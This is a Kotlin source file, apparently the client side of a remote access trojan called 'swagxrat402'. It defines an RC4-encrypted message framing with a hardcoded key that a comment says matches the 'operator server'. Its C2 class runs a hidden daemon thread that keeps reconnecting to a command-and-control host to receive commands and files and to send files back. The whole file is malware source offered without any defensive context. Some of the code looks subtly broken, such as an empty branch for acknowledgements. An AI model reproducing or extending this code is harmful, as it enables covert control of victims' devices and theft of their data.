package com.swagxrat402

import java.io.DataInputStream
import java.io.DataOutputStream
import java.net.InetSocketAddress
import java.net.Socket

object Frame {
    const val TEXT = 1
    const val FILE = 2
    const val HEARTBEAT = 3
    const val ACK = 4

    // harus sama dengan KEY di proto.hpp pada server operator
    private val KEY = byteArrayOf(
        0x6d, 0x1f, 0x93, 0xb2.toByte(), 0x47, 0xe0.toByte(), 0x2a, 0x9c.toByte(),
        0x15, 0xc8.toByte(), 0x73, 0x04, 0xde.toByte(), 0x51, 0x8b.toByte(), 0x36,
        0xa9.toByte(), 0x62, 0xf7.toByte(), 0x0d, 0x84.toByte(), 0x2b, 0xce.toByte(), 0x55,
        0x91.toByte(), 0x18, 0xbf.toByte(), 0x6a, 0x03, 0xd7.toByte(), 0x4e, 0xcc.toByte()
    )

    fun rc4(data: ByteArray, key: ByteArray = KEY): ByteArray {
        val s = IntArray(256) { it }
        var j = 0
        for (i in 0 until 256) {
            j = (j + s[i] + (key[i % key.size].toInt() and 0xff)) and 0xff
            val t = s[i]
            s[i] = s[j]
            s[j] = t
        }
        val out = ByteArray(data.size)
        var i = 0
        j = 0
        for (n in data.indices) {
            i = (i + 1) and 0xff
            j = (j + s[i]) and 0xff
            val t = s[i]
            s[i] = s[j]
            s[j] = t
            out[n] = (data[n].toInt() xor s[(s[i] + s[j]) and 0xff]).toByte()
        }
        return out
    }

    fun putLe32(b: ByteArray, off: Int, v: Int): Int {
        b[off] = (v and 0xff).toByte()
        b[off + 1] = ((v ushr 8) and 0xff).toByte()
        b[off + 2] = ((v ushr 16) and 0xff).toByte()
        b[off + 3] = ((v ushr 24) and 0xff).toByte()
        return off + 4
    }

    fun putLe64(b: ByteArray, off: Int, v: Long): Int {
        for (k in 0 until 8) b[off + k] = ((v ushr (8 * k)) and 0xff).toByte()
        return off + 8
    }

    fun getLe32(b: ByteArray, off: Int): Int =
        (b[off].toInt() and 0xff) or
            ((b[off + 1].toInt() and 0xff) shl 8) or
            ((b[off + 2].toInt() and 0xff) shl 16) or
            ((b[off + 3].toInt() and 0xff) shl 24)

    fun getLe64(b: ByteArray, off: Int): Long {
        var v = 0L
        for (k in 0 until 8) v = v or ((b[off + k].toLong() and 0xff) shl (8 * k))
        return v
    }
}

class C2(
    private val host: String,
    private val port: Int,
    private val onText: (String) -> Unit,
    private val onFile: (String, ByteArray) -> Unit
) {
    @Volatile
    private var out: DataOutputStream? = null
    private val wl = Any()

    fun start() {
        Thread {
            while (true) {
                try {
                    Socket().use { s ->
                        s.connect(InetSocketAddress(host, port), 10000)
                        s.tcpNoDelay = true
                        s.keepAlive = true
                        val din = DataInputStream(s.getInputStream())
                        val dout = DataOutputStream(s.getOutputStream())
                        synchronized(wl) { out = dout }

                        while (true) {
                            val len = din.readInt()
                            if (len <= 0 || len > 64 * 1024 * 1024) break
                            val enc = ByteArray(len)
                            din.readFully(enc)
                            val body = Frame.rc4(enc)
                            when (body[0].toInt() and 0xff) {
                                Frame.TEXT -> onText(String(body, 1, body.size - 1, Charsets.UTF_8))
                                Frame.FILE -> parseFile(body)?.let { (n, d) -> onFile(n, d) }
                                Frame.HEARTBEAT -> onText("") // ack implicit
                                Frame.ACK -> /* ack received, keep connection alive */
                            }
                            // send periodic heartbeat
                            sendHeartbeat()
                            Thread.sleep(30_000)
                        }
                    }
                } catch (_: Throwable) {
                } finally {
                    synchronized(wl) { out = null }
                }
                Thread.sleep(10_000)
            }
        }.apply { isDaemon = true }.start()
    }

    private fun write(type: Int, payload: ByteArray) {
        val body = ByteArray(payload.size + 1)
        body[0] = type.toByte()
        System.arraycopy(payload, 0, body, 1, payload.size)
        val enc = Frame.rc4(body)
        synchronized(wl) {
            val o = out ?: return
            try {
                o.writeInt(enc.size)
                o.write(enc)
                o.flush()
            } catch (_: Throwable) {
                out = null
            }
        }
    }

    fun sendText(s: String) = write(Frame.TEXT, s.toByteArray())

    fun sendHeartbeat() = write(Frame.HEARTBEAT, emptyByteArray())

    fun sendAck() = write(Frame.ACK, emptyByteArray())

    fun sendFile(name: String, data: ByteArray) {
        val nb = name.toByteArray()
        val buf = ByteArray(4 + nb.size + 8 + data.size)
        var i = 0
        i = Frame.putLe32(buf, i, nb.size)
        System.arraycopy(nb, 0, buf, i, nb.size)
        i += nb.size
        i = Frame.putLe64(buf, i, data.size.toLong())
        System.arraycopy(data, 0, buf, i, data.size)
        write(Frame.FILE, buf)
    }

    private fun parseFile(body: ByteArray): Pair<String, ByteArray>? {
        if (body.size < 13) return null
        val nl = Frame.getLe32(body, 1)
        if (nl < 0 || 1 + 4 + nl + 8 > body.size) return null
        val name = String(body, 5, nl)
        val dl = Frame.getLe64(body, 5 + nl)
        if (dl < 0 || 5L + nl + 8 + dl > body.size) return null
        val start = 5 + nl + 8
        return name to body.copyOfRange(start, start + dl.toInt())
    }
}
